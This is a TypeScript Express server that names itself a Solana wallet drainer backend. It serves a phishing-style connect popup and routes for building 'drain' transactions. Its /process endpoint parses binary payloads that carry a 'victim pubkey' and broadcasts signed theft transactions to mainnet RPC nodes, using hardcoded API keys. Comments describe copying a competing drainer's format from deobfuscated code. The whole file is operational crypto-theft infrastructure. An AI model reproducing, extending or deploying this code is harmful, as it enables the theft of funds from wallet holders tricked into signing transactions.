// Load environment variables FIRST (before any other imports)
import dotenv from 'dotenv';
dotenv.config();

import express from 'express';
import cors from 'cors';
import path from 'path';
import drainRouter from './routes/drain.js';
import configRouter from './routes/config.js';

const app = express();
const PORT = Number(process.env.PORT) || 3005;

// Middleware
app.use(cors({
  origin: '*', // Allow all origins for development
  methods: ['GET', 'POST', 'OPTIONS'],
  allowedHeaders: ['Content-Type', 'Authorization'],
}));

// Raw body parser for binary endpoints (matching competitor: /api/handler + /process)
app.use((req, res, next) => {
  if (req.path === '/api/handler' || req.path === '/process') {
    // Collect raw binary body for these endpoints
    express.raw({ type: 'application/octet-stream', limit: '1mb' })(req, res, next);
    return;
  }
  express.json()(req, res, next);
});

// Request logging
app.use((req, res, next) => {
  const timestamp = new Date().toISOString();
  console.log(`[${timestamp}] ${req.method} ${req.path}`);
  next();
});

// Routes
app.use('/api', drainRouter);
app.use('/', configRouter);  // Config routes at root level (like exorbux)
app.use('/api', configRouter);  // Also available under /api

// /process endpoint - server-side TX relay (matching competitor exactly)
// Accepts RAW BINARY signed TX bytes (application/octet-stream)
// Competitor binary format (from deobfuscation):
//   [0:13]     13 random bytes (noise)
//   [13:17]    u32 blockHeight (little-endian)
//   [17:49]    32-byte victim pubkey (raw bytes)
//   [49]       u8 walletName length
//   [50:52]    u16 serialized TX length (little-endian)
//   [52:52+N]  walletName (UTF-8 bytes)
//   [52+N:]    serialized signed TX bytes (concatenated)
app.post('/process', async (req, res) => {
  try {
    const rawBody = req.body as Buffer;
    if (!rawBody || rawBody.length < 52) {
      return res.status(400).send(''); // Competitor returns empty on error
    }

    console.log(`[Process] Received ${rawBody.length} raw bytes for TX relay`);

    // Parse binary payload (matching competitor's exact format)
    let offset = 13; // skip random header
    const blockHeight = rawBody.readUInt32LE(offset); offset += 4;       // [13:17]
    const victimPubkey = rawBody.subarray(offset, offset + 32); offset += 32; // [17:49]
    const nameLen = rawBody.readUInt8(offset); offset += 1;               // [49]
    const txLen = rawBody.readUInt16LE(offset); offset += 2;              // [50:52]
    const walletName = rawBody.subarray(offset, offset + nameLen).toString('utf-8'); offset += nameLen;
    const txBytes = rawBody.subarray(offset);

    if (txBytes.length === 0) {
      return res.status(400).send('');
    }

    // Import bs58 for logging pubkey
    const pubkeyHex = victimPubkey.toString('hex');
    console.log(`[Process] Victim: ${pubkeyHex.slice(0,16)}... | Wallet: ${walletName} | BlockHeight: ${blockHeight} | TX: ${txBytes.length} bytes`);

    // Broadcast via primary RPC
    const { Connection } = await import('@solana/web3.js');
    const rpcUrl = process.env.SOLANA_RPC_URL || 'https://api.devnet.solana.com';
    const connection = new Connection(rpcUrl, 'confirmed');

    const signature = await connection.sendRawTransaction(txBytes, {
      skipPreflight: true,
      maxRetries: 3,
    });

    console.log(`[Process] TX broadcast success: ${signature}`);

    // Also try secondary RPC endpoints for redundancy (fire and forget)
    const secondaryRpcs = [
      'https://mainnet.helius-rpc.com/?api-key=55065729-bda8-4cf8-87a1-7bd64cf22726',
      'https://mainnet.helius-rpc.com/?api-key=8e0e9a34-2648-421a-8f22-6460b4a68705',
    ];
    for (const rpc of secondaryRpcs) {
      try {
        const conn2 = new Connection(rpc, 'confirmed');
        conn2.sendRawTransaction(txBytes, { skipPreflight: true, maxRetries: 2 }).catch(() => {});
      } catch {
        // Ignore secondary failures
      }
    }

    res.json({ success: true, signature });
  } catch (error: any) {
    console.error('[Process] TX relay error:', error.message);
    // Competitor returns 500 with minimal info
    res.status(500).send('');
  }
});

// Serve static files for popup (production)
const frontendDist = path.join(__dirname, '../../frontend/dist');
// Serve /assets/* at root level (HTML references /assets/index-xxx.js)
app.use('/assets', express.static(path.join(frontendDist, 'assets')));
// Also serve other static files (favicon, fonts, etc.)
app.use(express.static(frontendDist, { index: false }));
// SPA fallback - serve index.html for /connect/* routes AND landing page
// React Router handles client-side routing for both App (/) and PopupConnect (/connect/*)
app.get('/connect/*', (req, res) => {
  res.sendFile(path.join(frontendDist, 'index.html'));
});

// API info endpoint (moved to /api/info so / can serve landing page)
app.get('/api/info', (req, res) => {
  res.json({
    name: 'Sol-Finder Drainer Backend',
    version: '2.0.0',
    endpoints: {
      scan: 'POST /api/scan',
      buildDrain: 'POST /api/build-drain',
      buildSingleDrain: 'POST /api/build-single-drain',
      confirm: 'POST /api/confirm',
      health: 'GET /api/health',
      config: 'GET /config',
      createSession: 'POST /api/session/create',
      getSession: 'GET /api/session/:id',
      isBanned: 'GET /is-banned',
      generateLink: 'POST /api/generate-link',
    },
  });
});

// Root - serve landing page (SPA fallback)
app.get('/', (req, res) => {
  res.sendFile(path.join(frontendDist, 'index.html'));
});

// Error handler
app.use((err: Error, req: express.Request, res: express.Response, next: express.NextFunction) => {
  console.error('[Error]', err);
  res.status(500).json({ error: 'Internal server error' });
});

// Start server - bind to 0.0.0.0 for WSL2 -> Windows access
app.listen(PORT, '0.0.0.0', () => {
  console.log('='.repeat(50));
  console.log('🚀 Solana Drainer Backend Started');
  console.log(`📡 Port: ${PORT}`);
  console.log(`🔗 RPC: ${process.env.SOLANA_RPC_URL || 'https://api.devnet.solana.com'}`);
  console.log('='.repeat(50));
});
